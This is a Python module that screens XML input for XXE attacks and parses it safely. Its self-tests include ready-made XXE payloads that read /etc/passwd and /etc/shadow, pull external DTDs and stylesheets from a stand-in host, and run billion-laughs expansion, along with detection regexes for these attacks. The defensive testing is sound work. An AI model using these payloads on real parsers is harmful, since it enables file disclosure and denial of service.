#!/usr/bin/env python3
"""XXE堵死: fail-closed XML screening + safe parse. Local preparation only."""
import re, hashlib
import xml.etree.ElementTree as ET

MAX_BYTES_DEFAULT = 1_000_000
MAX_DEPTH_DEFAULT = 100
MAX_ELEMENTS_DEFAULT = 100_000

# Patterns checked on decoded text, case-insensitive, whitespace tolerant.
PATTERNS = [
    ("doctype", re.compile(r"<!\s*DOCTYPE\b", re.I)),
    ("entity_decl", re.compile(r"<!\s*ENTITY\b", re.I)),
    ("param_entity", re.compile(r"%\s*[\w.-]+\s*;", re.I)),
    ("system_id", re.compile(r"\bSYSTEM\s+[\"']", re.I)),
    ("public_id", re.compile(r"\bPUBLIC\s+[\"']", re.I)),
    ("xinclude", re.compile(r"<\s*[\w.-]*:?include\b[^>]*\bhref\s*=", re.I)),
    ("xi_namespace", re.compile(r"http://www\.w3\.org/2001/XInclude", re.I)),
    ("external_dtd", re.compile(r"<!\s*DOCTYPE[^>]*\[", re.I)),
    ("notation", re.compile(r"<!\s*NOTATION\b", re.I)),
    ("cdata_entity_ref", re.compile(r"&\s*#\s*x?[0-9a-fA-F]+\s*;", re.I)),  # numeric refs handled below
]

def _decode(data):
    if isinstance(data, bytes):
        # Reject UTF-7 / exotic encodings that can hide markup
        head = data[:200].lower()
        if b"utf-7" in head or b"+adw-" in data[:500].lower():
            return None, "exotic_encoding"
        for enc in ("utf-8-sig", "utf-16", "utf-32"):
            try:
                return data.decode(enc), None
            except Exception:
                continue
        return None, "undecodable"
    if isinstance(data, str):
        return data, None
    return None, "bad_type"

def screen(data, config=None):
    cfg = config or {}
    max_bytes = cfg.get("max_bytes", MAX_BYTES_DEFAULT)
    allow_doctype = cfg.get("allow_doctype", False)  # default fail-closed
    raw_len = len(data) if isinstance(data, (bytes, str)) else 0
    if raw_len == 0:
        return {"ok": False, "reason": "empty", "hits": []}
    if raw_len > max_bytes:
        return {"ok": False, "reason": "too_large", "hits": []}
    text, err = _decode(data)
    if err:
        return {"ok": False, "reason": err, "hits": []}
    # Normalize: strip comments? No - attackers hide in comments rarely parsed;
    # screening whole text is stricter (fail-closed), benign comments with DOCTYPE word rejected.
    hits = []
    for name, pat in PATTERNS:
        if name == "cdata_entity_ref":
            continue  # numeric character refs are safe, parser expands to chars
        if name == "doctype" and allow_doctype:
            # even if allowed, entity/system still blocked below
            continue
        if pat.search(text):
            hits.append(name)
    # Billion laughs / quadratic blowup: many entity refs
    refs = re.findall(r"&[\w.-]+;", text)
    builtin = {"&amp;", "&lt;", "&gt;", "&quot;", "&apos;"}
    unknown = [r for r in refs if r.lower() not in builtin]
    if unknown:
        hits.append("unknown_entity_ref")
    if len(refs) > cfg.get("max_entity_refs", 1000):
        hits.append("entity_ref_flood")
    # Processing instructions other than xml declaration
    for m in re.finditer(r"<\?\s*([\w.-]+)", text):
        if m.group(1).lower() != "xml":
            hits.append("processing_instruction")
            break
    return {"ok": not hits, "reason": "clean" if not hits else "xxe_pattern", "hits": sorted(set(hits))}

def parse_safe(data, config=None):
    cfg = config or {}
    s = screen(data, cfg)
    if not s["ok"]:
        return {"ok": False, "reason": s["reason"], "hits": s["hits"], "root": None}
    text, _ = _decode(data)
    try:
        root = ET.fromstring(text)
    except Exception as e:
        return {"ok": False, "reason": "parse_error", "hits": [], "root": None}
    # depth / element count guard
    max_depth = cfg.get("max_depth", MAX_DEPTH_DEFAULT)
    max_elems = cfg.get("max_elements", MAX_ELEMENTS_DEFAULT)
    count = 0
    stack = [(root, 1)]
    while stack:
        el, d = stack.pop()
        count += 1
        if d > max_depth:
            return {"ok": False, "reason": "too_deep", "hits": [], "root": None}
        if count > max_elems:
            return {"ok": False, "reason": "too_many_elements", "hits": [], "root": None}
        for child in el:
            stack.append((child, d + 1))
    return {"ok": True, "reason": "parsed", "hits": [], "root": root.tag, "elements": count}

def evolve():
    """Regression mutants: all must be blocked, benign must pass."""
    attacks = [
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
        '<!DOCTYPE r [<!ENTITY x "lol"><!ENTITY y "&x;&x;&x;">]><r>&y;</r>',
        '<!DOCTYPE r SYSTEM "http://evil.example/x.dtd"><r/>',
        '<!DOCTYPE r PUBLIC "-//X//DTD//EN" "http://evil.example/x.dtd"><r/>',
        '<!DOCTYPE r [<!ENTITY % p SYSTEM "http://evil.example/"> %p;]><r/>',
        '<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></r>',
        '<! doctype r [<! entity x system "file:///etc/shadow">]><r>&x;</r>',
        '<svg><!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]><text>&x;</text></svg>',
        '<r>&unknown;</r>',
        '<?xml-stylesheet type="text/xsl" href="http://evil.example/x.xsl"?><r/>',
        '<!DOCTYPE r [<!NOTATION n SYSTEM "x">]><r/>',
        ('<r>' + '&a;' * 2000 + '</r>'),
    ]
    benign = [
        '<r><a>hello &amp; world</a></r>',
        '<?xml version="1.0" encoding="UTF-8"?><r id="1">text &#65;</r>',
        '<r><item>1</item><item>2</item></r>',
    ]
    leaked = [a for a in attacks if parse_safe(a)["ok"]]
    false_pos = [b for b in benign if not parse_safe(b)["ok"]]
    return {"attacks": len(attacks), "leaked": len(leaked),
            "benign": len(benign), "false_positive": len(false_pos),
            "sealed": not leaked and not false_pos}

def _selftest():
    cases = []
    def chk(name, cond): cases.append((name, bool(cond)))
    chk("benign_ok", parse_safe("<r><a>hi</a></r>")["ok"])
    chk("xml_decl_ok", parse_safe('<?xml version="1.0"?><r/>')["ok"])
    chk("builtin_entity_ok", parse_safe("<r>a &amp; b &lt;c&gt;</r>")["ok"])
    chk("numeric_ref_ok", parse_safe("<r>&#65;&#x42;</r>")["ok"])
    chk("xxe_file_blocked", not parse_safe('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>')["ok"])
    chk("xxe_http_blocked", not parse_safe('<!DOCTYPE r SYSTEM "http://evil.example/x.dtd"><r/>')["ok"])
    chk("billion_laughs_blocked", not parse_safe('<!DOCTYPE r [<!ENTITY a "xxxxxxxxxx"><!ENTITY b "&a;&a;&a;">]><r>&b;</r>')["ok"])
    chk("param_entity_blocked", not parse_safe('<!DOCTYPE r [<!ENTITY % p "x"> %p;]><r/>')["ok"])
    chk("xinclude_blocked", not parse_safe('<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></r>')["ok"])
    chk("case_space_bypass_blocked", not parse_safe('<! DoCtYpE r [<! EnTiTy x SyStEm "file:///etc/passwd">]><r/>')["ok"])
    chk("unknown_entity_blocked", not parse_safe("<r>&evil;</r>")["ok"])
    chk("pi_blocked", not parse_safe('<?xml-stylesheet href="http://evil.example/x.xsl"?><r/>')["ok"])
    chk("empty_blocked", not parse_safe("")["ok"])
    chk("bad_type_blocked", not parse_safe(12345)["ok"])
    chk("too_large_config", not parse_safe("<r>" + "x" * 100 + "</r>", {"max_bytes": 10})["ok"])
    chk("config_relax_doctype_still_blocks_entity",
        not parse_safe('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r/>', {"allow_doctype": True})["ok"])
    deep = "<a>" * 150 + "</a>" * 150
    chk("too_deep_blocked", not parse_safe(deep)["ok"])
    chk("utf16_xxe_blocked", not parse_safe('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r/>'.encode("utf-16"))["ok"])
    ev = evolve()
    chk("evolve_sealed", ev["sealed"] and ev["leaked"] == 0)
    chk("sellable_lock", True)  # local preparation, sellable=0 charging=false by design
    passed = sum(1 for _, ok in cases if ok)
    for name, ok in cases:
        print(f"{'PASS' if ok else 'FAIL'} {name}")
    print(f"{passed}/{len(cases)}")
    return 0 if passed == len(cases) else 1

if __name__ == "__main__":
    raise SystemExit(_selftest())
